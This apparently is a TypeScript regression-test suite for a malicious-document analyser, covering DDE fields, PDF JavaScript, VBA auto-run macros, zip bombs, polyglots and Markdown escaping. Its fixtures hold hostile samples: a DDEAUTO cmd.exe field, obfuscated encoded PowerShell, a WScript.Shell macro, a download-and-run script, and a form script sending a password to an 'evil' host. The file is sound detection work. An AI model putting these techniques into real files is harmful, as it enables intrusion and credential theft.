/**
 * Regression tests for docs/reviews/file-content-analysis-review.md: one block per finding (F-01 … F-13, L-01 … L-12,
 * I-01 … I-02 where testable). Fixtures are built in code with benign marker strings.
 */
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { describe, it } from 'node:test';
import { deflateRawSync, deflateSync } from 'node:zlib';
import { analyzeFile, AUTO_RUN_NAMES as STATIC_AUTO_RUN, inspect, scoreFindings, stringRuns, type FileAnalysis } from '../shared/fileAnalysis';
import { cfbReadBudget, parseCfb } from '../shared/fileContent/cfb';
import { excerptAt, tidyLines } from '../shared/fileContent/decode';
import { wordFields } from '../shared/fileContent/extract/ooxml';
import { decodePdfNames } from '../shared/fileContent/extract/pdf';
import { LIMITS } from '../shared/fileContent/limits';
import { contentMarkdown, mdCode, mdText } from '../shared/fileContent/markdown';
import { nameHazards, safeName, safeSegment } from '../shared/fileContent/names';
import { AUTO_RUN_NAMES, decompressOvba } from '../shared/fileContent/ovba';
import { CONTEXT_FACTS, isRemotePath, runRules, templateRisk } from '../shared/fileContent/rules';
import { mergeContent, stoppedFinding, supersedesTitle } from '../shared/fileContent/score';
import type { ContentFinding, ContentReport } from '../shared/fileContent/types';
import { collectUrls, joinStringLiterals, looksRecipientSpecific, redactUrl, trimTail, urlKey, urlsFromText } from '../shared/fileContent/urls';
import { findAppendedZip, readZipDirectory } from '../shared/fileContent/zip';
import { normalizeFileContent } from '../shared/graph/normalize/filecontent';
import { fileContentInvestigation } from '../src/lib/fileContentGraph';
import { pickLookups } from '../src/lib/fileContentPipeline';
import type { UrlRow } from '../shared/fileContent/enrich';
import type { UrlLookup } from '../shared/types';
import { cfb, docx, enc, findingBy, hasTitle, ole1, ovbaCompress, PE_STUB, rtf, run, titles, vbaProject, xlsx, zip } from './contentFixtures';

const cat = (...parts: (string | Uint8Array)[]): Uint8Array => {
  const bs = parts.map((p) => (typeof p === 'string' ? Uint8Array.from(p, (c) => c.charCodeAt(0) & 255) : p));
  const out = new Uint8Array(bs.reduce((n, b) => n + b.length, 0));
  let o = 0;
  for (const b of bs) { out.set(b, o); o += b.length; }
  return out;
};
const html = (body: string) => `<!doctype html><html><head><title>t</title></head><body>${body}</body></html>`;
const level = (r: ContentReport) => scoreFindings(r.findings).level;
const timed = async <T,>(f: () => Promise<T>): Promise<[T, number]> => { const t = performance.now(); const v = await f(); return [v, performance.now() - t]; };
const merged = async (bytes: Uint8Array, name: string) => { const base = await analyzeFile(bytes, name); const rep = await run(bytes, name); return { base, rep, m: mergeContent(base, rep) }; };
const u16 = (b: Uint8Array, o: number) => b[o] | (b[o + 1] << 8);
const u32 = (b: Uint8Array, o: number) => (b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24)) >>> 0;
const put32 = (b: Uint8Array, o: number, v: number) => { b[o] = v & 255; b[o + 1] = (v >>> 8) & 255; b[o + 2] = (v >>> 16) & 255; b[o + 3] = (v >>> 24) & 255; };

/* ------------------------------------------------------------------ F-01 */

describe('F-01: hostile inputs cannot force the timeout, and a timeout is scored', () => {
  it('the exact quadratic inputs from the review finish quickly', async () => {
    const cases: [Uint8Array | string, string][] = [
      ['x = ' + 'Shell'.repeat(120_000), 'a.vbs'],
      ['a,b\n' + '\n'.repeat(200_000), 'a.csv'],
      [docx({ paragraphs: ['a' + ' '.repeat(100_000) + 'b'] }), 'spaces.docx'],
      [rtf({ text: 'a' + ' '.repeat(100_000) + 'b' }), 'spaces.rtf'],
      ['DDEAUTO' + ' '.repeat(50_000) + '"' + ' '.repeat(50_000), 'dde.txt'],
    ];
    for (const [b, n] of cases) {
      const [, ms] = await timed(() => run(b, n));
      assert.ok(ms < 4000, `${n} took ${Math.round(ms)} ms`);
    }
    const lines = tidyLines(`a${' '.repeat(100_000)}\n\n\n\nb \t\nc`);
    assert.equal(lines, 'a\n\nb\nc');
  });
  it('the padded DDE document (dos2.docx) is analysed in full: both high findings survive', async () => {
    const f = docx({
      paragraphs: ['This document is protected. Click Enable Editing to view.'],
      fields: ['DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"'],
      rels: [{ type: 'attachedTemplate', target: 'https://t.example/x.dotm', external: true }],
      extra: [{ name: 'word/embeddings/data.csv', data: '\n'.repeat(1_000_000) }],
    });
    const [r, ms] = await timed(() => run(f, 'dos2.docx'));
    assert.ok(ms < 8000, `took ${Math.round(ms)} ms`);
    assert.equal(findingBy(r, /DDE field or formula runs a command/)?.severity, 'high');
    assert.equal(findingBy(r, /Remote template injection/)?.severity, 'high');
  });
  it('a timed-out or failed analysis adds a medium finding; the level cannot stay "no findings"', () => {
    const base = inspect(enc('just some harmless text here'), 'a.txt') as FileAnalysis;
    assert.equal(base.level, 'no-findings');
    for (const stop of ['timeout', 'failed'] as const) {
      const m = mergeContent(base, null, [], stop);
      assert.ok(m.findings.some((f) => f.severity === 'medium' && /could not finish \(possible evasion\)/.test(f.title)), stop);
      assert.notEqual(m.level, 'no-findings');
      assert.ok(m.score > base.score);
      assert.ok(!m.findings.some((f) => /No suspicious traits found/.test(f.title)), 'the static "nothing found" line is gone');
    }
    const c = mergeContent(base, null, [], 'cancelled');
    assert.equal(c.findings.find((f) => /cancelled/.test(f.title))?.severity, 'info');
    assert.equal(mergeContent(base, null).score, base.score, 'no state, no change');
    assert.equal(stoppedFinding('timeout').rule, 'completeness');
    const u = mergeContent(base, null, [], 'unavailable');
    const gap = u.findings.find((f) => /Content analysis did not run/.test(f.title));
    assert.equal(gap?.severity, 'info', 'a worker that did not load is a visible gap');
    assert.ok(!u.findings.some((f) => /possible evasion/.test(f.title)), 'and never blamed on the file');
    assert.equal(u.score, base.score);
  });
  it('compound-file streams sharing one sector chain are read once (no copy blow-up)', async () => {
    const n = 400;
    const big = new Uint8Array(512 * 1024).fill(0x41);
    big.set([0x10, 0, 0, 0, 2, 0], 0);
    const bytes = cfb([{ path: 'big', data: big }, ...Array.from({ length: n }, (_, i) => ({ path: `s${i}\u0001Ole10Native`.slice(-31), data: enc('x') }))]);
    // point every small stream at the big stream's chain
    const dirOff = 512 + u32(bytes, 0x30) * 512;
    const bigStart = u32(bytes, dirOff + 128 + 0x74), bigSize = u32(bytes, dirOff + 128 + 0x78);
    for (let i = 2; i < n + 2; i++) { put32(bytes, dirOff + i * 128 + 0x74, bigStart); put32(bytes, dirOff + i * 128 + 0x78, bigSize); }
    const [r, ms] = await timed(() => run(bytes, 'shared.doc'));
    assert.ok(ms < 5000, `took ${Math.round(ms)} ms`);
    assert.equal(r.kind, 'ole');
    const c = parseCfb(bytes, 4000, 64 * 1024);
    assert.ok(!('error' in c));
    if (!('error' in c)) {
      const s = c.entries.find((e) => e.name === 'big')!;
      assert.equal(c.read(s), null, 'over the read budget');
      assert.ok(c.readCapped());
    }
    assert.ok(cfbReadBudget(1000) > 2000);
  });
  it('the rules stop at the soft time budget and say so', () => {
    let t = 0;
    const ctx = { name: 'x', fileKind: 'text', entries: [], facts: [], texts: [], urls: [], embedded: [], truncated: [], notOpened: [], expired: () => ++t > 2 };
    const out = runRules(ctx);
    const f = out.find((x) => /did not run: the time budget/.test(x.title));
    assert.ok(f && f.partial);
  });
});

/* ------------------------------------------------------------------ F-02 / L-08 */

describe('F-02 and L-08', () => {
  it('decode.ts passes ignoreBOM, which the Worker types require', () => {
    const src = readFileSync('shared/fileContent/decode.ts', 'utf8');
    assert.ok(!/\{ fatal: true \}/.test(src));
  });
  it('a rule that throws marks its finding partial (the report is then incomplete)', () => {
    const out = runRules({ name: 'x', fileKind: 'text', entries: [], facts: [], texts: [], urls: [], embedded: [], truncated: [], notOpened: [] }, [{ id: 'boom', title: 'Boom', run() { throw new Error('kaput'); } }]);
    assert.equal(out[0].partial, true);
    assert.ok(readFileSync('shared/fileContent/analyze.ts', 'utf8').includes('!findings.some((f) => f.partial)'));
  });
});

/* ------------------------------------------------------------------ F-03 */

describe('F-03: cuts are visible', () => {
  it('a 17 MB PDF with its script at the end: the script is read and the report is partial', async () => {
    const pad = ' '.repeat(17 * 1024 * 1024);
    const f = cat('%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n', pad, '\n2 0 obj\n<< /S /JavaScript /JS (app.launchURL\\("https://tail.example/x"\\)) >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n');
    const r = await run(f, 'big.pdf');
    assert.equal(r.complete, false);
    assert.ok(r.truncated.some((t) => t.limit === 'pdf-size'));
    assert.ok(hasTitle(r, /PDF JavaScript opens links/), JSON.stringify(titles(r)));
    assert.ok(r.urls.some((u) => u.host === 'tail.example'));
  });
  it('an encrypted PDF and failed stream inflates are "not opened" steps', async () => {
    const f = enc('%PDF-1.4\n1 0 obj\n<< /Length 12 /Filter /FlateDecode >>\nstream\nnot-deflate!\nendstream\nendobj\ntrailer\n<< /Encrypt 2 0 R /Root 1 0 R >>\n%%EOF\n');
    const r = await run(f, 'enc.pdf');
    assert.equal(r.complete, false);
    assert.ok(r.notOpened.some((n) => /encrypted PDF/.test(n.reason)));
    assert.ok(r.notOpened.some((n) => /could not be inflated/.test(n.reason)));
    assert.ok(hasTitle(r, /PDF is encrypted/));
  });
  it('extractor caps live in LIMITS and trip by name', async () => {
    for (const k of ['maxPdfBytes', 'maxPdfStreams', 'maxRtfObjects', 'maxVbaModules', 'maxOleChildren', 'maxOleTextBytes', 'maxRelsParts', 'maxWordParts', 'maxSheets', 'maxSlides', 'maxScripts', 'maxDataUris', 'maxPdfEmbedded']) assert.ok(k in LIMITS, k);
    const many = html(Array.from({ length: LIMITS.maxScripts + 5 }, (_, i) => `<script>var a${i} = 1;</script>`).join(''));
    const r = await run(many, 'many.html');
    assert.ok(r.truncated.some((t) => t.limit === 'scripts'));
    const objs = rtf({ text: Array.from({ length: LIMITS.maxRtfObjects + 2 }, () => '{\\object{\\*\\objdata 0105}}').join('') });
    assert.ok((await run(objs, 'o.rtf')).truncated.some((t) => t.limit === 'rtf-objects'));
    const sources = readdirSync('shared/fileContent/extract').map((f) => readFileSync(`shared/fileContent/extract/${f}`, 'utf8')).join('\n');
    assert.ok(!/\.slice\(0, (?:40|60|80|200|400)\)\)/.test(sources), 'no silent part caps left in the extractors');
  });
});

/* ------------------------------------------------------------------ F-04 */

const objStmPdf = (js: string): Uint8Array => {
  const body = `1 0 << /S /JavaScript /JS (${js}) >>`;
  const z = deflateSync(Buffer.from(body, 'latin1'));
  return cat('%PDF-1.4\n5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Length ', String(z.length), ' /Filter /FlateDecode >>\nstream\n', z, '\nendstream\nendobj\ntrailer\n<< /Root 5 0 R >>\n%%EOF\n');
};

describe('F-04: classic techniques', () => {
  it('a DDE field split across runs is joined and detected', async () => {
    const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
    const doc = `<w:document ${W}><w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p></w:body></w:document>`;
    const f = zip([{ name: '[Content_Types].xml', data: '<Types/>' }, { name: 'word/document.xml', data: doc }]);
    const r = await run(f, 'split.docx');
    assert.equal(findingBy(r, /DDE field/)?.severity, 'high', JSON.stringify(titles(r)));
    assert.deepEqual(wordFields('<w:fldChar w:fldCharType="begin"/><w:instrText>A</w:instrText><w:fldChar w:fldCharType="begin"/><w:instrText>B</w:instrText><w:fldChar w:fldCharType="end"/><w:instrText>C</w:instrText><w:fldChar w:fldCharType="separate"/><w:instrText>not code</w:instrText><w:fldChar w:fldCharType="end"/>'), ['B', 'AC']);
  });
  it('PDF JavaScript inside a compressed object stream is a high finding', async () => {
    const r = await run(objStmPdf('app.launchURL\\("https://objstm.example/x"\\); this.exportDataObject\\({nLaunch:2}\\)'), 'objstm.pdf');
    assert.equal(findingBy(r, /PDF JavaScript opens links, launches or exports files/)?.severity, 'high', JSON.stringify(titles(r)));
    const quiet = await run(objStmPdf('var x = 1;'), 'quiet.pdf');
    assert.equal(findingBy(quiet, /PDF contains JavaScript/)?.severity, 'medium');
  });
  it('/Launch and #xx-escaped names are read', async () => {
    const launch = enc('%PDF-1.4\n1 0 obj\n<< /Type /Action /S /Launch /F (cmd.exe) >>\nendobj\ntrailer\n<< >>\n');
    assert.equal(findingBy(await run(launch, 'l.pdf'), /launch action starts a program/)?.severity, 'high');
    const esc = enc('%PDF-1.4\n1 0 obj\n<< /S /J#61vaScript /J#53 (app.launchURL\\("https://hex.example/"\\)) >>\nendobj\n2 0 obj\n<< /S /#55RI /U#52I (https://named.example/x) >>\nendobj\n');
    const r = await run(esc, 'esc.pdf');
    assert.ok(hasTitle(r, /PDF JavaScript/), JSON.stringify(titles(r)));
    assert.ok(r.urls.some((u) => u.host === 'named.example'));
    assert.equal(decodePdfNames('/J#61vaScript (a#41b) /U#52I'), '/JavaScript (a#41b) /URI');
  });
  it('content findings replace the static PDF keyword findings without lowering them', async () => {
    const f = enc('%PDF-1.4\n1 0 obj\n<< /OpenAction 2 0 R >>\nendobj\n2 0 obj\n<< /S /JavaScript /JS (var x = 1;) >>\nendobj\n');
    const { base, m } = await merged(f, 'auto.pdf');
    assert.ok(base.findings.some((x) => x.title === 'PDF runs JavaScript automatically on open'));
    assert.ok(!m.findings.some((x) => x.title === 'PDF runs JavaScript automatically on open'), 'replaced, not counted twice');
    assert.equal(m.findings.find((x) => x.title === 'PDF contains JavaScript')?.severity, 'high', 'raised to the static severity');
    assert.ok(m.score >= base.score);
  });
  it('every fact an extractor records is read by a rule or listed as context', () => {
    const files = ['shared/fileContent/analyze.ts', ...readdirSync('shared/fileContent/extract').map((f) => `shared/fileContent/extract/${f}`)];
    const ids = new Set<string>();
    for (const f of files) {
      const src = readFileSync(f, 'utf8');
      // the id expression: a literal, or a condition whose branches are literals (the literals after the "?")
      for (const m of src.matchAll(/addFact\(\{\s*id:\s*([^,]+),/g)) { const expr = m[1].includes('?') ? m[1].slice(m[1].indexOf('?')) : m[1]; for (const q of expr.matchAll(/'([a-z0-9-]+)'/g)) ids.add(q[1]); }
      for (const m of src.matchAll(/\? '([a-z0-9-]+)' : '([a-z0-9-]+)'/g)) { if (ids.has(m[1]) || ids.has(m[2])) { ids.add(m[1]); ids.add(m[2]); } }
    }
    assert.ok(ids.size > 40, `found ${ids.size} fact ids`);
    const rules = readFileSync('shared/fileContent/rules.ts', 'utf8').replace(/export const CONTEXT_FACTS[^\n]*\n/, '');
    const orphans = [...ids].filter((id) => !CONTEXT_FACTS.has(id) && !rules.includes(`'${id}'`));
    assert.deepEqual(orphans, []);
  });
});

/* ------------------------------------------------------------------ F-05 */

describe('F-05: a content finding never lowers the score', () => {
  it('RTF with an OLE object: the merged score is not below the static one', async () => {
    const f = rtf({ objclass: 'Word.Document.8', objdata: ole1('Word.Document.8', enc('hello object data')) });
    const { base, m } = await merged(f, 'obj.rtf');
    assert.ok(base.findings.some((x) => x.title === 'RTF with embedded OLE objects' && x.severity === 'high'));
    assert.ok(m.score >= base.score, `${m.score} < ${base.score}`);
    assert.equal(m.findings.find((x) => x.title === 'Embedded OLE objects')?.severity, 'high');
  });
  it('every supersedes title in the rules, at every severity pair', () => {
    const src = readFileSync('shared/fileContent/rules.ts', 'utf8');
    const titlesIn = new Set<string>();
    for (const m of src.matchAll(/\[((?:'(?:[^'\\\n]|\\.)+'(?:,\s*)?)+)\]\)/g)) for (const q of m[1].matchAll(/'((?:[^'\\\n]|\\.)+)'/g)) if (/^[A-Z]/.test(q[1])) titlesIn.add(q[1].replace(/\\'/g, "'"));
    assert.ok(titlesIn.size >= 10, [...titlesIn].join(' | '));
    const sevs = ['info', 'low', 'medium', 'high'] as const;
    for (const pattern of titlesIn) {
      const title = pattern.replace('*', '3');
      assert.ok(supersedesTitle(pattern, title));
      for (const bs of sevs) for (const cs of sevs) {
        const base = { name: 'x', findings: [{ severity: bs, title }], ...scoreFindings([{ severity: bs, title }]) } as unknown as FileAnalysis;
        const content: ContentFinding = { rule: 'r', severity: cs, title: `content: ${title}`, supersedes: [pattern] };
        const m = mergeContent(base, null, [content]);
        assert.ok(m.score >= base.score, `${pattern}: ${bs} replaced by ${cs} lowered ${base.score} to ${m.score}`);
      }
    }
  });
});

/* ------------------------------------------------------------------ F-06 */

describe('F-06: one macro project counts once', () => {
  it('a harmless docm: no "macro-enabled document" container finding and no ".bin hides its type"', async () => {
    const bin = cfb(vbaProject([{ name: 'M', code: 'Sub FormatTable()\r\n Selection.Font.Bold = True\r\nEnd Sub' }]));
    const f = docx({ extra: [{ name: 'word/vbaProject.bin', data: bin }, { name: 'word/embeddings/oleObject1.bin', data: cfb([{ path: 'x', data: enc('object') }]) }] });
    const r = await run(f, 'report.docm');
    assert.ok(hasTitle(r, /Contains a VBA macro project/));
    assert.ok(!hasTitle(r, /Container holds a macro-enabled document/), JSON.stringify(titles(r)));
    assert.ok(!hasTitle(r, /hides its real type/), JSON.stringify(titles(r)));
    assert.ok(r.entries[0].flags.includes('macro-document'), 'the document itself is still a macro document');
  });
  it('a real .docm nested in a zip is still a macro-enabled document', async () => {
    const bin = cfb(vbaProject([{ name: 'M', code: 'Sub A()\r\nEnd Sub' }]));
    const inner = docx({ extra: [{ name: 'word/vbaProject.bin', data: bin }] });
    const r = await run(zip([{ name: 'invoice.docm', data: inner }]), 'a.zip');
    assert.ok(hasTitle(r, /Container holds a macro-enabled document/));
  });
});

/* ------------------------------------------------------------------ F-07 */

describe('F-07: the Markdown export holds no live link, HTML or secret', () => {
  it('hostile names and excerpts are escaped, defanged and redacted', async () => {
    const f = zip([{ name: '**IMPORTANT** [open](https://n.example.test).txt', data: 'Read [Login](javascript:alert(1)) enable content now https://user:hunter2@creds.example.test/reset?token=SECRET123abc456 ![](https://img.example.test/p.png)' }, { name: '<img src=x onerror=alert(1)>.txt', data: 'hello world, nothing here' }]);
    const r = await run(f, 'a.zip');
    r.findings.push({ rule: 'x', severity: 'low', title: 'Probe', evidence: [{ entry: 'e', excerpt: r.excerpt.slice(0, 300) }] });
    const md = contentMarkdown(r);
    assert.ok(!/(?<!\\)\[[^\]`]*(?<!\\)\]\((?!\s)/.test(md.replace(/`[^`]*`/g, '')), 'no Markdown link outside code spans');
    assert.ok(!md.replace(/`[^`]*`/g, '').includes('<img'), 'no raw HTML outside code spans');
    assert.ok(!md.includes('hunter2'), 'URL credentials are stripped');
    assert.ok(!/https?:\/\//i.test(md), 'every URL is defanged');
    assert.ok(!md.includes('SECRET123abc456'), 'token-like query values are redacted by default');
    assert.ok(contentMarkdown(r, {}, { redact: false }).includes('SECRET123abc456'), 'redaction can be switched off');
    assert.equal(mdText('*a* [b](c) <i>'), '\\*a\\* \\[b\\]\\(c\\) \\<i\\>');
    assert.equal(mdCode('a`b'), "`a'b`");
  });
  it('evidence excerpts are inert', () => {
    const e = excerptAt('see https://user:pw@x.example/a?b=1 and javascript:alert(1)', 0, 3);
    assert.ok(!e.includes('pw@') && !/https?:\/\//.test(e) && e.includes('hxxps://x[.]example') && e.includes('javascript[:]'), e);
  });
});

/* ------------------------------------------------------------------ F-08 / F-10 */

describe('F-08 and F-10: URL picks', () => {
  it('decoys in a script cannot push the real hyperlink out of the automatic lookups', async () => {
    const decoys = Array.from({ length: 12 }, (_, i) => `"https://bit.ly/decoy${i}"`).join(',');
    const r = await run(html(`<a href="https://real-phish.example.test/owa/login">Sign in</a><script>var d = [${decoys}];</script>`), 'lure.html');
    const picks = pickLookups(r.urls);
    assert.ok(r.urls.findIndex((u) => u.host === 'real-phish.example.test') >= 10, 'the decoys do outrank it');
    assert.ok(picks.some((u) => u.host === 'real-phish.example.test'), 'yet it is looked up');
    assert.equal(picks.length, 10);
  });
  it('recipient-specific links are recognised', () => {
    assert.ok(looksRecipientSpecific('https://phish.example/login?token=abc123SECRET'));
    assert.ok(looksRecipientSpecific('https://x.example/r?u=alice%40corp.example'));
    assert.ok(looksRecipientSpecific('https://x.example/i/alice@corp.example/start'));
    assert.ok(looksRecipientSpecific('https://x.example/t/a8F3kQ9zL2mN7pR4sT6vW1xY'));
    assert.ok(!looksRecipientSpecific('https://www.example.com/products/shoes?page=2'));
  });
});

/* ------------------------------------------------------------------ F-09 */

describe('F-09: appended archives are opened', () => {
  it('a PDF followed by a zip: the zip is opened and flagged as a polyglot', async () => {
    const pdfPart = enc('%PDF-1.4\n1 0 obj\n<< >>\nendobj\ntrailer\n<< >>\n%%EOF\n');
    const z = zip([{ name: 'evil.exe', data: PE_STUB }, { name: 'run.js', data: 'WScript.Echo(1)' }]);
    const r = await run(cat(pdfPart, z), 'poly.pdf');
    assert.ok(hasTitle(r, /appended to the file \(polyglot\)/), JSON.stringify(titles(r)));
    assert.ok(hasTitle(r, /Archive contains an executable|Document embeds an executable/));
    assert.ok(r.entries.some((e) => /appended ZIP › evil\.exe$/.test(e.path)));
    assert.ok(findAppendedZip(cat(pdfPart, z)));
    assert.equal(findAppendedZip(pdfPart), null);
  });
  it('a self-extractor layout (offsets from the file start) is read in place', async () => {
    const z = zip([{ name: 'payload.exe', data: PE_STUB }]);
    const pe = new Uint8Array(4096); pe.set(PE_STUB);
    const all = cat(pe, z);
    // rewrite the offsets as a self-extractor would: counted from the start of the whole file
    const cd = all.length - 22 - (all.length - 22 - (pe.length + u32(z, z.length - 22 + 16)));
    const cdStart = pe.length + u32(z, z.length - 22 + 16);
    put32(all, cdStart + 42, u32(all, cdStart + 42) + pe.length);
    put32(all, all.length - 22 + 16, cdStart);
    void cd;
    const found = findAppendedZip(all);
    assert.ok(found?.absolute);
    const r = await run(all, 'setup.exe');
    assert.ok(r.entries.some((e) => /payload\.exe$/.test(e.path) && e.flags.includes('executable')), JSON.stringify(r.entries.map((e) => e.path)));
  });
});

/* ------------------------------------------------------------------ F-11 */

/** A zip whose central directory lists `n` names that all point at the first entry's data. */
function overlapping(n: number, data: Uint8Array): Uint8Array {
  const z = zip([{ name: 'a0000.bin', data }]);
  const eocd = z.length - 22;
  const cdOff = u32(z, eocd + 16);
  const rec = z.subarray(cdOff, eocd);
  const cds: Uint8Array[] = [];
  for (let i = 0; i < n; i++) { const c = rec.slice(); const nm = `a${String(i).padStart(4, '0')}.bin`; for (let k = 0; k < nm.length; k++) c[46 + k] = nm.charCodeAt(k); cds.push(c); }
  const cd = cat(...cds);
  const end = z.slice(eocd);
  end[8] = n & 255; end[9] = n >> 8; end[10] = n & 255; end[11] = n >> 8;
  put32(end, 12, cd.length);
  return cat(z.subarray(0, cdOff), cd, end);
}

describe('F-11: archive limits count work, not only time', () => {
  it('overlapping entries are read once and reported', async () => {
    const f = overlapping(300, new Uint8Array(2 * 1024 * 1024));
    const [r, ms] = await timed(() => run(f, 'overlap.zip'));
    assert.ok(ms < 5000, `${Math.round(ms)} ms`);
    assert.ok(hasTitle(r, /Overlapping archive entries/), JSON.stringify(titles(r)));
    assert.ok(r.stats.bytesRead <= 2 * 1024 * 1024 + 1024, `${r.stats.bytesRead} bytes inflated`);
    assert.equal(r.complete, false);
  });
  it('a lying header is a decompression bomb, and truncated output counts toward the total', async () => {
    const r = await run(zip([{ name: 'liar.bin', data: new Uint8Array(40 * 1024 * 1024), claimUsize: 100 }]), 'liar.zip');
    assert.ok(hasTitle(r, /Possible decompression bomb/));
    assert.ok(r.stats.bytesRead > 1024 * 1024, 'the inflate work was counted');
    assert.ok(r.stats.bytesRead <= LIMITS.maxEntryBytes);
  });
  it('the declared-ratio check refuses before inflating', async () => {
    const small = deflateRawSync(Buffer.alloc(10));
    const r = await run(zip([{ name: 'claim.bin', data: new Uint8Array(10), rawData: small, claimUsize: 4 * 1024 * 1024 }]), 'claim.zip');
    assert.ok(r.notOpened.some((n) => /compression ratio above 250:1/.test(n.reason)), JSON.stringify(r.notOpened));
    assert.equal(r.stats.bytesRead, 0);
  });
  it('the ratio cap bounds inflate output even when the header is small', async () => {
    const r = await run(zip([{ name: 'r.bin', data: new Uint8Array(40 * 1024 * 1024), claimUsize: 500 * 1024 }]), 'r.zip');
    assert.ok(r.notOpened.some((n) => /inflated past a 250:1 ratio/.test(n.reason)), JSON.stringify(r.notOpened));
    assert.ok(r.stats.bytesRead <= 11 * 1024 * 1024, `${r.stats.bytesRead}`);
  });
  it('the total-entries limit is checked at its boundary, before inflating', async () => {
    const inner = (k: number) => zip(Array.from({ length: 1990 }, (_, i) => ({ name: `${k}-${i}.txt`, data: 'x', store: true })));
    const r = await run(zip([{ name: 'a.zip', data: inner(1) }, { name: 'b.zip', data: inner(2) }, { name: 'c.zip', data: inner(3) }]), 'outer.zip');
    assert.ok(r.entries.length <= LIMITS.maxEntriesTotal);
    assert.ok(r.entries.length >= LIMITS.maxEntriesTotal - 10);
    assert.ok(r.truncated.some((t) => t.limit === 'entries-total'));
  });
  it('the total-text limit is checked at its boundary', async () => {
    const files = Array.from({ length: 5 }, (_, i) => ({ name: `t${i}.txt`, data: `${'word '.repeat(LIMITS.maxTextPerEntry / 5 - 10)}` }));
    const r = await run(zip(files), 'text.zip');
    assert.ok(r.truncated.some((t) => t.limit === 'text-total'));
  });
});

/* ------------------------------------------------------------------ F-12 */

describe('F-12: severity calibration', () => {
  it('company templates are medium; macro templates and odd hosts are high', async () => {
    const t = (target: string) => docx({ rels: [{ type: 'attachedTemplate', target, external: true }] });
    assert.equal(findingBy(await run(t('https://templates.corp.example/Normal.dotx'), 'a.docx'), /Remote template/)?.severity, 'medium');
    assert.equal(findingBy(await run(t('https://t.example/x.dotm'), 'b.docx'), /Remote template/)?.severity, 'high');
    assert.equal(findingBy(await run(t('http://192.0.2.5/t'), 'c.docx'), /Remote template/)?.severity, 'high');
    assert.equal(templateRisk('https://bit.ly/abc'), 'a link shortener');
  });
  it('a local drive template path is info; a UNC host path is high', async () => {
    const local = await run(docx({ rels: [{ type: 'attachedTemplate', target: 'file:///C:\\Users\\me\\Templates\\Corp.dotx', external: true }] }), 'l.docx');
    assert.ok(!local.findings.some((f) => f.severity === 'high'), JSON.stringify(titles(local)));
    assert.equal(findingBy(local, /local file path/)?.severity, 'info');
    assert.ok(isRemotePath('\\\\leak.example\\share\\a.png'));
    assert.ok(isRemotePath('file://leak.example/share/x'));
    assert.ok(isRemotePath('file:////leak.example/share/x'));
    assert.ok(!isRemotePath('file:///C:/Users/x.dotx'));
    assert.ok(!isRemotePath('file:///home/x/t.dotx'));
    assert.ok(!isRemotePath('\\\\?\\C:\\x'));
  });
  it('an admin install script is medium, not a high dropper', async () => {
    const r = await run('$u = "https://downloads.corp.example/agent.msi"\nInvoke-WebRequest -Uri $u -OutFile "$env:TEMP\\agent.msi"\nStart-Process msiexec.exe -ArgumentList "/i $env:TEMP\\agent.msi /qn" -Wait\n', 'install.ps1');
    assert.equal(findingBy(r, /downloads and runs code/)?.severity, 'medium', JSON.stringify(r.findings.map((f) => `${f.severity} ${f.title}`)));
    const inZip = await run(zip([{ name: 'install.ps1', data: 'Invoke-WebRequest -Uri https://x.example/a.exe -OutFile a.exe\nStart-Process a.exe' }]), 'z.zip');
    assert.equal(findingBy(inZip, /downloads and runs code/)?.severity, 'high', 'inside an archive it is a dropper');
  });
  it('application login code posting to a relative path is not exfiltration; to an absolute address it is', async () => {
    const own = "document.querySelector('form').onsubmit = (e) => { e.preventDefault(); const password = document.getElementById('password').value; fetch('/api/login', { method: 'POST', body: JSON.stringify({ password }) }); };";
    assert.ok(!hasTitle(await run(own, 'login.js'), /sends them out/));
    const evil = own.replace("'/api/login'", "'https://collect.evil.example/p'");
    assert.ok(hasTitle(await run(evil, 'login.js'), /reads field values and sends them out/));
  });
  it('a standalone Python script with a URL is not "macro or script contains web addresses"', async () => {
    const r = await run('import requests\nr = requests.get("https://api.example.com/v1/items")\nprint(r.json())\n', 'tool.py');
    assert.ok(!hasTitle(r, /Macro or script contains web addresses/), JSON.stringify(titles(r)));
  });
});

/* ------------------------------------------------------------------ F-13 */

describe('F-13: other detection gaps', () => {
  it('RTF \\bin object data is decoded', async () => {
    const raw = ole1('Package', PE_STUB);
    const f = cat('{\\rtf1\\ansi {\\object\\objemb{\\*\\objclass Package}{\\*\\objdata \\bin', String(raw.length), ' ', raw, '}}Hello\\par}');
    const r = await run(f, 'bin.rtf');
    assert.ok(hasTitle(r, /An object hides an executable/), JSON.stringify(titles(r)));
  });
  it('ActiveX auto-run events, caret obfuscation and split strings are seen', async () => {
    const ink = await run(cfb(vbaProject([{ name: 'M', code: 'Private Sub InkPicture1_Painted(ByVal hDC As Long, ByVal Rect As MSINKAUTLib.IInkRectangle)\r\n MsgBox 1\r\nEnd Sub' }])), 'a.doc');
    assert.ok(hasTitle(ink, /runs automatically/), JSON.stringify(titles(ink)));
    assert.equal(AUTO_RUN_NAMES, STATIC_AUTO_RUN, 'one list for the static check and content analysis');
    assert.ok(AUTO_RUN_NAMES.test('Sub Frame1_Layout()') && AUTO_RUN_NAMES.test('Document_ContentControlOnEnter') && !AUTO_RUN_NAMES.test('Sub FormatTable()'));
    const caret = await run('cmd /c p^o^w^e^r^s^h^e^l^l -w hidden -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA', 'x.bat');
    assert.ok(hasTitle(caret, /PowerShell runs an encoded/), JSON.stringify(titles(caret)));
    const split = await run(cfb(vbaProject([{ name: 'M', code: 'Sub A()\r\n Set o = CreateObject("WScr" & "ipt.Sh" & "ell")\r\n o.Run "calc"\r\nEnd Sub' }])), 'b.doc');
    assert.ok(hasTitle(split, /starts programs|downloads and runs/), JSON.stringify(titles(split)));
    assert.equal(joinStringLiterals('x = "ht" & "tp://a" + \'.example\''), 'x = "http://a.example"');
  });
